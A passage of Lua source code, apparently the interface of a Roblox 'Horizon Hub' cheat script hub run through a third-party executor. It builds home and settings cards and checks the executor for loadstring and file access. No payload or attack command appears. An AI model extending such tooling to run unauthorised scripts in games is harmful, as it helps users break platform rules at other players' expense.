	Sidebar.BackgroundColor3 = activeConfig.Sidebar
	Sidebar.BackgroundTransparency = 0
	ConsoleHeader.BackgroundColor3 = activeConfig.Sidebar
	ConsoleHeader.BackgroundTransparency = 0

	local accentColor = GetAccentColor()
	TitleLabel.TextColor3 = accentColor
	EmptyNoticeLabel.TextColor3 = activeConfig.MutedText

	if FrameContainer:FindFirstChild("MainFrameStroke") then
		FrameContainer.MainFrameStroke.Color = activeConfig.IsRainbow and RainbowColor or activeConfig.Stroke
	end

	for _, childBtn in ipairs(Sidebar:GetChildren()) do
		if childBtn:IsA("TextButton") then
			if childBtn.Name == CurrentCategory then
				TweenService:Create(childBtn, TweenInfo.new(0.25, Enum.EasingStyle.Quad), {BackgroundColor3 = activeConfig.Card, TextColor3 = activeConfig.Text, BackgroundTransparency = 0}):Play()
				if childBtn:FindFirstChild("SelectionBar") then 
					childBtn.SelectionBar.Visible = true 
					TweenService:Create(childBtn.SelectionBar, TweenInfo.new(0.25), {BackgroundColor3 = accentColor, Size = UDim2.new(0, 4, 0, 18)}):Play()
				end
			else
				TweenService:Create(childBtn, TweenInfo.new(0.25, Enum.EasingStyle.Quad), {TextColor3 = activeConfig.MutedText, BackgroundTransparency = 1, BackgroundColor3 = activeConfig.Card}):Play()
				if childBtn:FindFirstChild("SelectionBar") then childBtn.SelectionBar.Visible = false end
			end
		end
	end
end

local function AnimateCardEntrance(cardFrame)
	cardFrame.BackgroundTransparency = 0.4
	TweenService:Create(cardFrame, TweenInfo.new(0.22, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
		BackgroundTransparency = 0
	}):Play()
end

RenderScriptsViewEngine = function(searchFilter)
	ClearViewportFrameElements()
	local activeTheme = Themes[CurrentTheme]

	if CurrentCategory == "Home" then
		if not GridLayout.Parent then GridLayout.Parent = ContentContainer end
		EmptyNoticeLabel.Visible = false
		SearchBox.Visible = false
		FilterSelector.Visible = false

		local UserCard = Instance.new("Frame")
		UserCard.BackgroundColor3 = activeTheme.Card
		UserCard.BorderSizePixel = 0
		UserCard.Parent = ContentContainer
		Instance.new("UICorner", UserCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(UserCard)

		local AvatarImage = Instance.new("ImageLabel")
		AvatarImage.Name = "UserAvatar"
		AvatarImage.Size = UDim2.new(0, 64, 0, 64)
		AvatarImage.Position = UDim2.new(0, 16, 0, 16)
		AvatarImage.BackgroundTransparency = 1
		AvatarImage.Image = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. LocalPlayer.UserId .. "&width=150&height=150&format=png"
		AvatarImage.Parent = UserCard
		Instance.new("UICorner", AvatarImage).CornerRadius = UDim.new(0, 32)

		local WelcomeBackText = Instance.new("TextLabel")
		WelcomeBackText.Text = "WELCOME BACK,"
		WelcomeBackText.Size = UDim2.new(1, -100, 0, 14)
		WelcomeBackText.Position = UDim2.new(0, 94, 0, 24)
		WelcomeBackText.Font = Enum.Font.GothamBold
		WelcomeBackText.TextSize = 10
		WelcomeBackText.TextColor3 = activeTheme.MutedText
		WelcomeBackText.TextXAlignment = Enum.TextXAlignment.Left
		WelcomeBackText.BackgroundTransparency = 1
		WelcomeBackText.Parent = UserCard

		local ProfileNameText = Instance.new("TextLabel")
		ProfileNameText.Text = LocalPlayer.DisplayName
		ProfileNameText.Size = UDim2.new(1, -100, 0, 22)
		ProfileNameText.Position = UDim2.new(0, 94, 0, 38)
		ProfileNameText.Font = Enum.Font.GothamBold
		ProfileNameText.TextSize = 16
		ProfileNameText.TextColor3 = activeTheme.Text
		ProfileNameText.TextXAlignment = Enum.TextXAlignment.Left
		ProfileNameText.BackgroundTransparency = 1
		ProfileNameText.Parent = UserCard

		local WelcomeDesc = Instance.new("TextLabel")
		WelcomeDesc.Text = "Welcome to Horizon! I hope you are having fun!"
		WelcomeDesc.Size = UDim2.new(1, -32, 0, 75)
		WelcomeDesc.Position = UDim2.new(0, 16, 0, 95)
		WelcomeDesc.Font = Enum.Font.GothamSemibold
		WelcomeDesc.TextSize = 11
		WelcomeDesc.TextColor3 = activeTheme.MutedText
		WelcomeDesc.TextWrapped = true
		WelcomeDesc.TextXAlignment = Enum.TextXAlignment.Left
		WelcomeDesc.TextYAlignment = Enum.TextYAlignment.Top
		WelcomeDesc.BackgroundTransparency = 1
		WelcomeDesc.Parent = UserCard

		local SupportCard = Instance.new("Frame")
		SupportCard.BackgroundColor3 = activeTheme.Card
		SupportCard.BorderSizePixel = 0
		SupportCard.Parent = ContentContainer
		Instance.new("UICorner", SupportCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(SupportCard)

		local SupportTitle = Instance.new("TextLabel")
		SupportTitle.Text = "EXECUTOR STATUS"
		SupportTitle.Size = UDim2.new(1, -32, 0, 20)
		SupportTitle.Position = UDim2.new(0, 16, 0, 14)
		SupportTitle.Font = Enum.Font.GothamBold
		SupportTitle.TextSize = 10
		SupportTitle.TextColor3 = activeTheme.MutedText
		SupportTitle.TextXAlignment = Enum.TextXAlignment.Left
		SupportTitle.BackgroundTransparency = 1
		SupportTitle.Parent = SupportCard

		local ExecName = (identifyexecutor and identifyexecutor()) or (getexecutorname and getexecutorname()) or "Unknown Executor"
		local ExecLabel = Instance.new("TextLabel")
		ExecLabel.Text = ExecName:upper()
		ExecLabel.Size = UDim2.new(1, -32, 0, 22)
		ExecLabel.Position = UDim2.new(0, 16, 0, 36)
		ExecLabel.Font = Enum.Font.GothamBold
		ExecLabel.TextSize = 14
		ExecLabel.TextColor3 = activeTheme.Text
		ExecLabel.TextXAlignment = Enum.TextXAlignment.Left
		ExecLabel.BackgroundTransparency = 1
		ExecLabel.Parent = SupportCard

		local HasFileIO = (readfile and writefile) and true or false
		local ExecutionSupported = (loadstring ~= nil and HasFileIO)

		local SupportBadge = Instance.new("TextLabel")
		SupportBadge.Size = UDim2.new(1, -32, 0, 26)
		SupportBadge.Position = UDim2.new(0, 16, 0, 68)
		SupportBadge.Font = Enum.Font.GothamBold
		SupportBadge.TextSize = 10
		SupportBadge.TextColor3 = ExecutionSupported and Color3.fromRGB(46, 204, 113) or Color3.fromRGB(241, 196, 15)
		SupportBadge.BackgroundColor3 = activeTheme.Background
		SupportBadge.Text = ExecutionSupported and "🟢 FULL SUPPORT" or "🟡 PARTIAL SUPPORT"
		SupportBadge.Parent = SupportCard
		Instance.new("UICorner", SupportBadge).CornerRadius = UDim.new(0, 6)

		local SystemStatusDesc = Instance.new("TextLabel")
		SystemStatusDesc.Text = "Your executor is fully supported."
		SystemStatusDesc.Size = UDim2.new(1, -32, 0, 110)
		SystemStatusDesc.Position = UDim2.new(0, 16, 0, 110)
		SystemStatusDesc.Font = Enum.Font.GothamSemibold
		SystemStatusDesc.TextSize = 11
		SystemStatusDesc.TextColor3 = activeTheme.MutedText
		SystemStatusDesc.TextWrapped = true
		SystemStatusDesc.TextXAlignment = Enum.TextXAlignment.Left
		SystemStatusDesc.TextYAlignment = Enum.TextYAlignment.Top
		SystemStatusDesc.BackgroundTransparency = 1
		SystemStatusDesc.Parent = SupportCard

		local DiscordCard = Instance.new("Frame")
		DiscordCard.BackgroundColor3 = activeTheme.Card
		DiscordCard.BorderSizePixel = 0
		DiscordCard.Parent = ContentContainer
		Instance.new("UICorner", DiscordCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(DiscordCard)

		local DiscordTitle = Instance.new("TextLabel")
		DiscordTitle.Text = "DISCORD SERVER"
		DiscordTitle.Size = UDim2.new(1, -32, 0, 20)
		DiscordTitle.Position = UDim2.new(0, 16, 0, 14)
		DiscordTitle.Font = Enum.Font.GothamBold
		DiscordTitle.TextSize = 10
		DiscordTitle.TextColor3 = activeTheme.MutedText
		DiscordTitle.TextXAlignment = Enum.TextXAlignment.Left
		DiscordTitle.BackgroundTransparency = 1
		DiscordTitle.Parent = DiscordCard

		local DiscordDesc = Instance.new("TextLabel")
		DiscordDesc.Text = "Join the Horizon community for updates, help, and scripts."
		DiscordDesc.Size = UDim2.new(1, -32, 0, 40)
		DiscordDesc.Position = UDim2.new(0, 16, 0, 40)
		DiscordDesc.Font = Enum.Font.GothamSemibold
		DiscordDesc.TextSize = 12
		DiscordDesc.TextColor3 = activeTheme.Text
		DiscordDesc.TextWrapped = true
		DiscordDesc.TextXAlignment = Enum.TextXAlignment.Left
		DiscordDesc.BackgroundTransparency = 1
		DiscordDesc.Parent = DiscordCard

		local DiscordBtn = Instance.new("TextButton")
		DiscordBtn.Size = UDim2.new(1, -32, 0, 36)
		DiscordBtn.Position = UDim2.new(0, 16, 1, -52)
		DiscordBtn.Text = "JOIN DISCORD"
		DiscordBtn.Font = Enum.Font.GothamBold
		DiscordBtn.TextSize = 13
		DiscordBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		DiscordBtn.BackgroundColor3 = Color3.fromRGB(88, 101, 242)
		DiscordBtn.Parent = DiscordCard
		Instance.new("UICorner", DiscordBtn).CornerRadius = UDim.new(0, 8)
		DiscordBtn.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			CopyDiscordInvite()
		end)
		
		local ExecutedCard = Instance.new("Frame")
		ExecutedCard.BackgroundColor3 = activeTheme.Card
		ExecutedCard.BorderSizePixel = 0
		ExecutedCard.Parent = ContentContainer
		Instance.new("UICorner", ExecutedCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(ExecutedCard)

		local ExecutedTitle = Instance.new("TextLabel")
		ExecutedTitle.Text = "TOTAL SCRIPTS EXECUTED"
		ExecutedTitle.Size = UDim2.new(1, -32, 0, 20)
		ExecutedTitle.Position = UDim2.new(0, 16, 0, 14)
		ExecutedTitle.Font = Enum.Font.GothamBold
		ExecutedTitle.TextSize = 10
		ExecutedTitle.TextColor3 = activeTheme.MutedText
		ExecutedTitle.TextXAlignment = Enum.TextXAlignment.Left
		ExecutedTitle.BackgroundTransparency = 1
		ExecutedTitle.Parent = ExecutedCard

		local CounterLabel = Instance.new("TextLabel")
		CounterLabel.Text = tostring(ClientConfig.ScriptsExecutedCount)
		CounterLabel.Size = UDim2.new(1, -32, 0, 70)
		CounterLabel.Position = UDim2.new(0, 16, 0, 40)
		CounterLabel.Font = Enum.Font.GothamBold
		CounterLabel.TextSize = 58
		CounterLabel.TextColor3 = GetAccentColor()
		CounterLabel.TextXAlignment = Enum.TextXAlignment.Left
		CounterLabel.BackgroundTransparency = 1
		CounterLabel.Parent = ExecutedCard

		local ExecutedDesc = Instance.new("TextLabel")
		ExecutedDesc.Text = "Counts the amount of scripts you have successfuly executed with Horizon."
		ExecutedDesc.Size = UDim2.new(1, -32, 0, 50)
		ExecutedDesc.Position = UDim2.new(0, 16, 1, -65)
		ExecutedDesc.Font = Enum.Font.GothamSemibold
		ExecutedDesc.TextSize = 11
		ExecutedDesc.TextColor3 = activeTheme.MutedText
		ExecutedDesc.TextWrapped = true
		ExecutedDesc.TextXAlignment = Enum.TextXAlignment.Left
		ExecutedDesc.TextYAlignment = Enum.TextYAlignment.Top
		ExecutedDesc.BackgroundTransparency = 1
		ExecutedDesc.Parent = ExecutedCard

		local TotalScriptsCard = Instance.new("Frame")
		TotalScriptsCard.BackgroundColor3 = activeTheme.Card
		TotalScriptsCard.BorderSizePixel = 0
		TotalScriptsCard.Parent = ContentContainer
		Instance.new("UICorner", TotalScriptsCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(TotalScriptsCard)

		local TotalScriptsTitle = Instance.new("TextLabel")
		TotalScriptsTitle.Text = "TOTAL SCRIPTS AVAILABLE"
		TotalScriptsTitle.Size = UDim2.new(1, -32, 0, 20)
		TotalScriptsTitle.Position = UDim2.new(0, 16, 0, 14)
		TotalScriptsTitle.Font = Enum.Font.GothamBold
		TotalScriptsTitle.TextSize = 10
		TotalScriptsTitle.TextColor3 = activeTheme.MutedText
		TotalScriptsTitle.TextXAlignment = Enum.TextXAlignment.Left
		TotalScriptsTitle.BackgroundTransparency = 1
		TotalScriptsTitle.Parent = TotalScriptsCard

		local TotalCounterLabel = Instance.new("TextLabel")
		TotalCounterLabel.Text = tostring(#MyCustomScripts)
		TotalCounterLabel.Size = UDim2.new(1, -32, 0, 70)
		TotalCounterLabel.Position = UDim2.new(0, 16, 0, 40)
		TotalCounterLabel.Font = Enum.Font.GothamBold
		TotalCounterLabel.TextSize = 58
		TotalCounterLabel.TextColor3 = GetAccentColor()
		TotalCounterLabel.TextXAlignment = Enum.TextXAlignment.Left
		TotalCounterLabel.BackgroundTransparency = 1
		TotalCounterLabel.Parent = TotalScriptsCard

		local TotalScriptsDesc = Instance.new("TextLabel")
		TotalScriptsDesc.Text = "The total amount of organized custom tools and scripts loaded inside Horizon Hub."
		TotalScriptsDesc.Size = UDim2.new(1, -32, 0, 50)
		TotalScriptsDesc.Position = UDim2.new(0, 16, 1, -65)
		TotalScriptsDesc.Font = Enum.Font.GothamSemibold
		TotalScriptsDesc.TextSize = 11
		TotalScriptsDesc.TextColor3 = activeTheme.MutedText
		TotalScriptsDesc.TextWrapped = true
		TotalScriptsDesc.TextXAlignment = Enum.TextXAlignment.Left
		TotalScriptsDesc.TextYAlignment = Enum.TextYAlignment.Top
		TotalScriptsDesc.BackgroundTransparency = 1
		TotalScriptsDesc.Parent = TotalScriptsCard

		ContentContainer.CanvasSize = UDim2.new(0, 0, 0, GridLayout.AbsoluteContentSize.Y + 20)
		return
	end

	if CurrentCategory == "Settings" then
		if not GridLayout.Parent then GridLayout.Parent = ContentContainer end
		EmptyNoticeLabel.Visible = false
		SearchBox.Visible = false
		FilterSelector.Visible = false

		local ThemeCard = Instance.new("Frame")
		ThemeCard.BackgroundColor3 = activeTheme.Card
		ThemeCard.BorderSizePixel = 0
		ThemeCard.ClipsDescendants = true
		ThemeCard.Parent = ContentContainer
		Instance.new("UICorner", ThemeCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(ThemeCard)

		local ThemeCardTitle = Instance.new("TextLabel")
		ThemeCardTitle.Text = "THEMES"
		ThemeCardTitle.Size = UDim2.new(1, -28, 0, 20)
		ThemeCardTitle.Position = UDim2.new(0, 14, 0, 14)
		ThemeCardTitle.Font = Enum.Font.GothamBold
		ThemeCardTitle.TextSize = 10
		ThemeCardTitle.TextColor3 = activeTheme.MutedText
		ThemeCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		ThemeCardTitle.BackgroundTransparency = 1
		ThemeCardTitle.Parent = ThemeCard

		local ActiveThemeBar = Instance.new("TextButton")
		ActiveThemeBar.Name = "ActiveThemeBar"
		ActiveThemeBar.Size = UDim2.new(1, -28, 0, 36)
		ActiveThemeBar.Position = UDim2.new(0, 14, 0, 38)
		ActiveThemeBar.Font = Enum.Font.GothamSemibold
		ActiveThemeBar.TextSize = 12
		ActiveThemeBar.Text = "  " .. CurrentTheme
		ActiveThemeBar.TextColor3 = activeTheme.Text
		ActiveThemeBar.BackgroundColor3 = activeTheme.Background
		ActiveThemeBar.TextXAlignment = Enum.TextXAlignment.Left
		ActiveThemeBar.ZIndex = 8
		ActiveThemeBar.Parent = ThemeCard
		Instance.new("UICorner", ActiveThemeBar).CornerRadius = UDim.new(0, 6)
		ApplyHoverAnimation(ActiveThemeBar, {BackgroundColor3 = Color3.fromRGB(26, 28, 27)}, {BackgroundColor3 = activeTheme.Background})

		local DropdownArrow = Instance.new("TextLabel")
		DropdownArrow.Size = UDim2.new(0, 30, 1, 0)
		DropdownArrow.Position = UDim2.new(1, -30, 0, 0)
		DropdownArrow.Font = Enum.Font.GothamBold
		DropdownArrow.TextSize = 10
		DropdownArrow.Text = DropdownExpanded and "▲" or "▼"
		DropdownArrow.TextColor3 = activeTheme.MutedText
		DropdownArrow.BackgroundTransparency = 1
		DropdownArrow.ZIndex = 9
		DropdownArrow.Parent = ActiveThemeBar

		local ThemeScroll = Instance.new("ScrollingFrame")
		ThemeScroll.Size = UDim2.new(1, -28, 0, DropdownExpanded and 115 or 0)
		ThemeScroll.Position = UDim2.new(0, 14, 0, 80)
		ThemeScroll.BackgroundTransparency = 1
		ThemeScroll.BorderSizePixel = 0
		ThemeScroll.ScrollBarThickness = 3
		ThemeScroll.ScrollBarImageColor3 = activeTheme.MutedText
		ThemeScroll.ZIndex = 12
		ThemeScroll.ClipsDescendants = true
		ThemeScroll.Parent = ThemeCard

		local ThemeListLayout = Instance.new("UIListLayout")
		ThemeListLayout.Padding = UDim.new(0, 4)
		ThemeListLayout.SortOrder = Enum.SortOrder.Name
		ThemeListLayout.Parent = ThemeScroll

		for themeName, config in pairs(Themes) do
			local TBtn = Instance.new("TextButton")
			TBtn.Name = themeName
			TBtn.Text = "  " .. themeName
			TBtn.Size = UDim2.new(1, -6, 0, 30)
			TBtn.Font = Enum.Font.GothamSemibold
			TBtn.TextSize = 11
			TBtn.TextColor3 = config.Text
			TBtn.BackgroundColor3 = config.Background
			TBtn.ZIndex = 13
			TBtn.TextXAlignment = Enum.TextXAlignment.Left
			TBtn.Parent = ThemeScroll
			Instance.new("UICorner", TBtn).CornerRadius = UDim.new(0, 5)

			local Indicator = Instance.new("Frame")
			Indicator.Size = UDim2.new(0, 3, 1, 0)
			Indicator.BackgroundColor3 = config.IsRainbow and RainbowColor or config.Accent
			Indicator.BorderSizePixel = 0
			Indicator.Parent = TBtn
			Instance.new("UICorner", Indicator).CornerRadius = UDim.new(0, 2)

			TBtn.MouseButton1Click:Connect(function()
				PlaySoundEffect(AUDIO_CLICK, 0.4)
				CurrentTheme = themeName
				ClientConfig.Theme = themeName
				SaveCurrentSettings()
				ApplyColorThemeScheme()
				RenderScriptsViewEngine("")
			end)
		end
		ThemeScroll.CanvasSize = UDim2.new(0, 0, 0, ThemeListLayout.AbsoluteContentSize.Y + 4)

		ActiveThemeBar.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			DropdownExpanded = not DropdownExpanded
			DropdownArrow.Text = DropdownExpanded and "▲" or "▼"
			ThemeCard.ClipsDescendants = not DropdownExpanded
			TweenService:Create(ThemeScroll, TweenInfo.new(0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Size = UDim2.new(1, -28, 0, DropdownExpanded and 115 or 0)}):Play()
		end)

		local BindCard = Instance.new("Frame")
		BindCard.BackgroundColor3 = activeTheme.Card
		BindCard.BorderSizePixel = 0
		BindCard.Parent = ContentContainer
		Instance.new("UICorner", BindCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(BindCard)

		local BindCardTitle = Instance.new("TextLabel")
		BindCardTitle.Text = "OPEN GUI KEYBIND"
		BindCardTitle.Size = UDim2.new(1, -28, 0, 20)
		BindCardTitle.Position = UDim2.new(0, 14, 0, 14)
		BindCardTitle.Font = Enum.Font.GothamBold
		BindCardTitle.TextSize = 10
		BindCardTitle.TextColor3 = activeTheme.MutedText
		BindCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		BindCardTitle.BackgroundTransparency = 1
		BindCardTitle.Parent = BindCard

		local BindButton = Instance.new("TextButton")
		BindButton.Size = UDim2.new(1, -28, 0, 36)
		BindButton.Position = UDim2.new(0, 14, 0, 38)
		BindButton.Font = Enum.Font.GothamSemibold
		BindButton.TextSize = 12
		BindButton.Text = ListeningForBind and "[Press Any Key...]" or "[" .. ClientConfig.ToggleKey .. "]"
		BindButton.TextColor3 = activeTheme.Text
		BindButton.BackgroundColor3 = activeTheme.Background
		BindButton.Parent = BindCard
		Instance.new("UICorner", BindButton).CornerRadius = UDim.new(0, 6)
		ApplyHoverAnimation(BindButton, {BackgroundColor3 = Color3.fromRGB(26, 28, 27)}, {BackgroundColor3 = activeTheme.Background})

		local BindDescLabel = Instance.new("TextLabel")
		BindDescLabel.Text = "Click the button above then press any key to set it as an open/close GUI keybind."
		BindDescLabel.Size = UDim2.new(1, -28, 0, 60)
		BindDescLabel.Position = UDim2.new(0, 14, 0, 84)
		BindDescLabel.Font = Enum.Font.GothamSemibold
		BindDescLabel.TextSize = 11
		BindDescLabel.TextColor3 = activeTheme.MutedText
		BindDescLabel.TextWrapped = true
		BindDescLabel.TextXAlignment = Enum.TextXAlignment.Left
		BindDescLabel.TextYAlignment = Enum.TextYAlignment.Top
		BindDescLabel.BackgroundTransparency = 1
		BindDescLabel.Parent = BindCard

		BindButton.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ListeningForBind = true
			BindButton.Text = "[Press Any Key...]"
		end)

		local MouseBindCard = Instance.new("Frame")
		MouseBindCard.BackgroundColor3 = activeTheme.Card
		MouseBindCard.BorderSizePixel = 0
		MouseBindCard.Parent = ContentContainer
		Instance.new("UICorner", MouseBindCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(MouseBindCard)

		local MouseBindCardTitle = Instance.new("TextLabel")
		MouseBindCardTitle.Text = "MOUSE UNLOCK KEYBIND"
		MouseBindCardTitle.Size = UDim2.new(1, -28, 0, 20)
		MouseBindCardTitle.Position = UDim2.new(0, 14, 0, 14)
		MouseBindCardTitle.Font = Enum.Font.GothamBold
		MouseBindCardTitle.TextSize = 10
		MouseBindCardTitle.TextColor3 = activeTheme.MutedText
		MouseBindCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		MouseBindCardTitle.BackgroundTransparency = 1
		MouseBindCardTitle.Parent = MouseBindCard

		local MouseBindButton = Instance.new("TextButton")
		MouseBindButton.Size = UDim2.new(1, -28, 0, 36)
		MouseBindButton.Position = UDim2.new(0, 14, 0, 38)
		MouseBindButton.Font = Enum.Font.GothamSemibold
		MouseBindButton.TextSize = 12
		MouseBindButton.Text = ListeningForMouseBind and "[Press Any Key...]" or "[" .. ClientConfig.UnlockMouseKey .. "]"
		MouseBindButton.TextColor3 = activeTheme.Text
		MouseBindButton.BackgroundColor3 = activeTheme.Background
		MouseBindButton.Parent = MouseBindCard
		Instance.new("UICorner", MouseBindButton).CornerRadius = UDim.new(0, 6)
		ApplyHoverAnimation(MouseBindButton, {BackgroundColor3 = Color3.fromRGB(26, 28, 27)}, {BackgroundColor3 = activeTheme.Background})

		local MouseBindDesc = Instance.new("TextLabel")
		MouseBindDesc.Text = "Toggle this key to force unlock your mouse in first-person lock games."
		MouseBindDesc.Size = UDim2.new(1, -28, 0, 60)
		MouseBindDesc.Position = UDim2.new(0, 14, 0, 84)
		MouseBindDesc.Font = Enum.Font.GothamSemibold
		MouseBindDesc.TextSize = 11
		MouseBindDesc.TextColor3 = activeTheme.MutedText
		MouseBindDesc.TextWrapped = true
		MouseBindDesc.TextXAlignment = Enum.TextXAlignment.Left
		MouseBindDesc.TextYAlignment = Enum.TextYAlignment.Top
		MouseBindDesc.BackgroundTransparency = 1
		MouseBindDesc.Parent = MouseBindCard

		MouseBindButton.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ListeningForMouseBind = true
			MouseBindButton.Text = "[Press Any Key...]"
		end)

		local SpecsCard = Instance.new("Frame")
		SpecsCard.BackgroundColor3 = activeTheme.Card
		SpecsCard.BorderSizePixel = 0
		SpecsCard.Parent = ContentContainer
		Instance.new("UICorner", SpecsCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(SpecsCard)

		local SpecsCardTitle = Instance.new("TextLabel")
		SpecsCardTitle.Text = "PERFORMANCE"
		SpecsCardTitle.Size = UDim2.new(1, -28, 0, 20)
		SpecsCardTitle.Position = UDim2.new(0, 14, 0, 14)
		SpecsCardTitle.Font = Enum.Font.GothamBold
		SpecsCardTitle.TextSize = 10
		SpecsCardTitle.TextColor3 = activeTheme.MutedText
		SpecsCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		SpecsCardTitle.BackgroundTransparency = 1
		SpecsCardTitle.Parent = SpecsCard

		local StatsToggleSwitch = Instance.new("TextButton")
		StatsToggleSwitch.Text = "" 
		StatsToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		StatsToggleSwitch.Position = UDim2.new(1, -64, 0, 38)
		StatsToggleSwitch.BackgroundColor3 = ClientConfig.ShowStats and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		StatsToggleSwitch.Parent = SpecsCard
		Instance.new("UICorner", StatsToggleSwitch).CornerRadius = UDim.new(1, 0)

		local StatsToggleKnob = Instance.new("Frame")
		StatsToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		StatsToggleKnob.Position = ClientConfig.ShowStats and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		StatsToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		StatsToggleKnob.Parent = StatsToggleSwitch
		Instance.new("UICorner", StatsToggleKnob).CornerRadius = UDim.new(1, 0)

		local ToggleDescLabel = Instance.new("TextLabel")
		ToggleDescLabel.Text = "Show or hide your ping and fps."
		ToggleDescLabel.Size = UDim2.new(1, -80, 0, 60)
		ToggleDescLabel.Position = UDim2.new(0, 14, 0, 84)
		ToggleDescLabel.Font = Enum.Font.GothamSemibold
		ToggleDescLabel.TextSize = 11
		ToggleDescLabel.TextColor3 = activeTheme.MutedText
		ToggleDescLabel.TextWrapped = true
		ToggleDescLabel.TextXAlignment = Enum.TextXAlignment.Left
		ToggleDescLabel.TextYAlignment = Enum.TextYAlignment.Top
		ToggleDescLabel.BackgroundTransparency = 1
		ToggleDescLabel.Parent = SpecsCard

		StatsToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.ShowStats = not ClientConfig.ShowStats
			SaveCurrentSettings()
			StatsToggleSwitch.BackgroundColor3 = ClientConfig.ShowStats and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(StatsToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {Position = ClientConfig.ShowStats and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)}):Play()
			StatsFrame.Visible = ClientConfig.ShowStats
		end)
		
		local ServerCard = Instance.new("Frame")
		ServerCard.BackgroundColor3 = activeTheme.Card
		ServerCard.BorderSizePixel = 0
		ServerCard.Parent = ContentContainer
		Instance.new("UICorner", ServerCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(ServerCard)

		local ServerCardTitle = Instance.new("TextLabel")
		ServerCardTitle.Text = "SERVER CONTROLS (TOP BAR)"
		ServerCardTitle.Size = UDim2.new(1, -28, 0, 20)
		ServerCardTitle.Position = UDim2.new(0, 14, 0, 14)
		ServerCardTitle.Font = Enum.Font.GothamBold
		ServerCardTitle.TextSize = 10
		ServerCardTitle.TextColor3 = activeTheme.MutedText
		ServerCardTitle.TextXAlignment = Enum.TextXAlignment.Left
		ServerCardTitle.BackgroundTransparency = 1
		ServerCardTitle.Parent = ServerCard

		local ServerToggleSwitch = Instance.new("TextButton")
		ServerToggleSwitch.Text = "" 
		ServerToggleSwitch.Size = UDim2.new(0, 50, 0, 26)
		ServerToggleSwitch.Position = UDim2.new(1, -64, 0, 38)
		ServerToggleSwitch.BackgroundColor3 = ClientConfig.ShowServerControls and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
		ServerToggleSwitch.Parent = ServerCard
		Instance.new("UICorner", ServerToggleSwitch).CornerRadius = UDim.new(1, 0)

		local ServerToggleKnob = Instance.new("Frame")
		ServerToggleKnob.Size = UDim2.new(0, 22, 0, 22)
		ServerToggleKnob.Position = ClientConfig.ShowServerControls and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)
		ServerToggleKnob.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		ServerToggleKnob.Parent = ServerToggleSwitch
		Instance.new("UICorner", ServerToggleKnob).CornerRadius = UDim.new(1, 0)
		
		ServerToggleSwitch.MouseButton1Click:Connect(function()
			PlaySoundEffect(AUDIO_CLICK, 0.4)
			ClientConfig.ShowServerControls = not ClientConfig.ShowServerControls
			SaveCurrentSettings()
			ServerToggleSwitch.BackgroundColor3 = ClientConfig.ShowServerControls and (activeTheme.IsRainbow and RainbowColor or activeTheme.Accent) or Color3.fromRGB(60, 60, 60)
			TweenService:Create(ServerToggleKnob, TweenInfo.new(0.2, Enum.EasingStyle.Quad), {Position = ClientConfig.ShowServerControls and UDim2.new(1, -24, 0.5, -11) or UDim2.new(0, 2, 0.5, -11)}):Play()
			ServerControlsFrame.Visible = ClientConfig.ShowServerControls
		end)

		local ServerDesc = Instance.new("TextLabel")
		ServerDesc.Text = "Show or hide the quick Rejoin and Server Hop buttons in the top navigation bar."
		ServerDesc.Size = UDim2.new(1, -80, 0, 60)
		ServerDesc.Position = UDim2.new(0, 14, 0, 84)
		ServerDesc.Font = Enum.Font.GothamSemibold
		ServerDesc.TextSize = 11
		ServerDesc.TextColor3 = activeTheme.MutedText
		ServerDesc.TextWrapped = true
		ServerDesc.TextXAlignment = Enum.TextXAlignment.Left
		ServerDesc.TextYAlignment = Enum.TextYAlignment.Top
		ServerDesc.BackgroundTransparency = 1
		ServerDesc.Parent = ServerCard

		local MusicCard = Instance.new("Frame")
		MusicCard.BackgroundColor3 = activeTheme.Card
		MusicCard.BorderSizePixel = 0
		MusicCard.Parent = ContentContainer
		Instance.new("UICorner", MusicCard).CornerRadius = UDim.new(0, 12)
		AnimateCardEntrance(MusicCard)

		local MusicCardTitle = Instance.new("TextLabel")
		MusicCardTitle.Text = "BACKGROUND MUSIC"
		MusicCardTitle.Size = UDim2.new(1, -28, 0, 20)
		MusicCardTitle.Position = UDim2.new(0, 14, 0, 14)
		MusicCardTitle.Font = Enum.Font.GothamBold
		MusicCardTitle.TextSize = 10
		MusicCardTitle.TextColor3 = activeTheme.MutedText
